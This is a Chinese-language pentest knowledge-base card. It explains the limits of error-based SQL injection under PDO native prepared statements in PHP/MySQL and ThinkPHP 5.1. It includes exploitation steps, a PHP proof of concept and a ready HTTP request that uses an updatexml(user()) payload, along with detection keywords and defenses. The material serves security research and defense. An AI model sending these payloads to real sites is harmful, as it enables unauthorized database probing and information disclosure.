---
id: web-generic-sqli-pdo-native-prepare-error-injection-boundary
title: PDO 原生预处理 prepare 阶段报错注入边界：updatexml(user()) 可回显、子查询取不到表数据
type: scenario
domain: web
path: web/generic/sqli
technique: pdo-native-prepare-error-injection-boundary
aliases:
- PDO 预编译报错注入
- EMULATE_PREPARES=false 报错
- prepare 阶段 updatexml
- Invalid parameter number 子查询
- ThinkPHP PDO 注入边界
tags:
- php
- pdo
- mysql
- sqli
- error-based
- prepared-statement
- updatexml
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V846
  verified_at: '2026-11-16T05:19:19+08:00'
  notes: 已对照原文与3张图核对（图01/03为同一张 ThinkPHP Connection.php:779 的 1105 XPath ~root@localhost~ 报错，图02为子查询改写后的 1064 语法错误）：EMULATE_PREPARES=false 默认、prepare 发送占位符 SQL/execute 传参、updatexml(user()) 回显、子查询取不到表数据、:name 伪占位符导致 Invalid parameter number 等叙述与原文一致；载体系 ThinkPHP 5.1.17 与 CVE-2018-16385 已单列既有卡覆盖。medium/confidence medium 保留：原文独立 PHP PoC 的 prepare() 抛错为文字描述，无对应截图（截图均来自 ThinkPHP 执行栈），且文中子查询失败截图为 1064 而非 Invalid parameter number，建议实测确认 prepare/execute 阶段归属。dedup rec=new（top 0.894 为通用 error-based 提取卡，非同链）。
---

## 一句话结论

当注入点位于 PDO `PDO::ATTR_EMULATE_PREPARES => false` 的原生预处理 SQL 文本中时，`prepare()` 阶段就把语句发给 MySQL 解析/编译：`updatexml`/`extractvalue` 配合 `user()`、`database()` 等可在编译期常量求值的库函数能当场报错回显；而依赖表数据的子查询在 prepare 阶段不会执行，既爆不出数据，还可能因占位符不匹配报 `Invalid parameter number: parameter was not defined`，这就是这类注入“只能爆基础信息”的原因。

## 原理

- **两种预处理模式**：
  - 模拟预处理（`ATTR_EMULATE_PREPARES=true`，PDO 默认）：PDO 在客户端把 SQL 与参数拼好后才发给 MySQL，`?`/`:name` 由 PDO 做转义替换；
  - 原生预处理（`false`，ThinkPHP 5.1.17 默认）：`prepare()` 只发送带占位符的 SQL 到 MySQL（COM_STMT_PREPARE），`execute()` 再发送参数值，二者分离。
- **注入发生在 prepare 文本里**：当用户可控内容被拼进 prepare 的 SQL 文本（如 ThinkPHP `order` 数组键进入 `ORDER BY`，或数组参数拼进 `IN (:where_id, <表达式>)`），注入的表达式随语句一起在 prepare 阶段被解析和编译。
- **编译期可求值的函数会触发报错**：MySQL 在解析/优化阶段会对常量表达式做求值，`user()`、`database()`、`version()`、`@@datadir` 等不依赖表数据，`updatexml(1,concat(0x7,user(),0x7e),1)` 会在 prepare 阶段执行并抛出 XPath 错误，错误信息带回显值（如 `'~root@localhost~'`）。
- **子查询取不到数据**：`(select username from users limit 1)` 这类子查询需要真正执行才能得到值，prepare 阶段不接触数据，不会触发数据相关报错；同时注入文本中若出现 `:name` 形态的伪占位符，PDO 会把它当作绑定参数，`bindValue`/`execute` 阶段因参数名不匹配抛 `Invalid parameter number: parameter was not defined`，语句根本走不到执行。
- **因此**：在原生预处理的 prepare 注入点，error-based 只能提取“编译期常量函数”的值；要读表内容需换用其它入口（可执行的注入位、盲注参数对齐等）或其它原语。

## 触发条件

- PHP 使用 PDO MySQL 且 `ATTR_EMULATE_PREPARES=false`（ThinkPHP 5.1 等框架默认）。
- 用户输入进入 `prepare()` 的 SQL 文本（标识符/order by/数组键等无法参数化的位置），且错误信息可回显。
- 注入表达式中的子查询不会被提前执行（需要表数据），适用于存在表依赖的信息提取。

## 利用步骤

1. 确认预处理模式：触发 SQL 异常观察是否为 MySQL 原生报错（`SQLSTATE[HY000]`）而非 PDO 客户端错误；或从框架/配置推断。
2. 用 `updatexml`/`extractvalue` + 库函数先验证可否在 prepare 阶段报错：`updatexml(1,concat(0x7,user(),0x7e),1)`。
3. 替换为 `database()`、`version()`、`@@datadir` 等继续收集；观察异常回显。
4. 尝试子查询时若出现 `Invalid parameter number` 或没有数据相关报错，说明被 prepare 语义挡住，转其它注入位/盲注路径。

## PoC

PHP 原生预处理在 prepare 阶段即报错：

```php
<?php
$params = [
    PDO::ATTR_ERRMODE          => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_EMULATE_PREPARES => false,
];
$db = new PDO('mysql:dbname=tpdemo;host=127.0.0.1;', 'root', 'root', $params);
try {
    $link = $db->prepare('SELECT * FROM users WHERE id in (:where_id, updatexml(0,concat(0xa,user()),0))');
} catch (\PDOException $e) {
    var_dump($e);   // 1105 XPath syntax error: ' root@localhost~'
}
```

ThinkPHP 5.1 的数组参数注入（同一 prepare 语义）：

```http
GET /public/index.php/index/index?username[0]=point&username[1]=1&username[2]=updatexml(1,concat(0x7,user(),0x7e),1)^&username[3]=0 HTTP/1.1
Host: target
```

回显 `SQLSTATE[HY000]: General error: 1105 XPath syntax error: '~root@localhost~'`；把 `user()` 换成子查询则报 `Invalid parameter number: parameter was not defined`。

## 变体与关联

- 具体载体 CVE-2018-16385（ThinkPHP 5.1.23 之前 order 数组键注入）见 [[web-generic-sqli-thinkphp5-order-array-key-field-injection]]。
- 模拟预处理下占位符劫持/标识符逃逸的相反思路见 [[web-generic-sqli-pdo-emulated-prepare-identifier]]、[[web-generic-sqli-question-mark-placeholder-shift-injection]]。
- 标识符位置无法参数化的通用原理见 [[web-generic-sqli-java-identifier-table-order-by-injection]]。

## 检测与防御

- 生产环境关闭错误回显与调试模式，避免 XPath/语法错误泄露库函数值。
- 对进入 prepare SQL 文本的标识符/排序字段做白名单；不要因“用了 PDO”而忽视拼接点。
- 检测：响应中出现 `XPath syntax error`、`Invalid parameter number`、`SQLSTATE[HY000]` 等 PDO/MySQL 异常特征；参数中出现 `updatexml`、`extractvalue`、`user()`、`@@`。
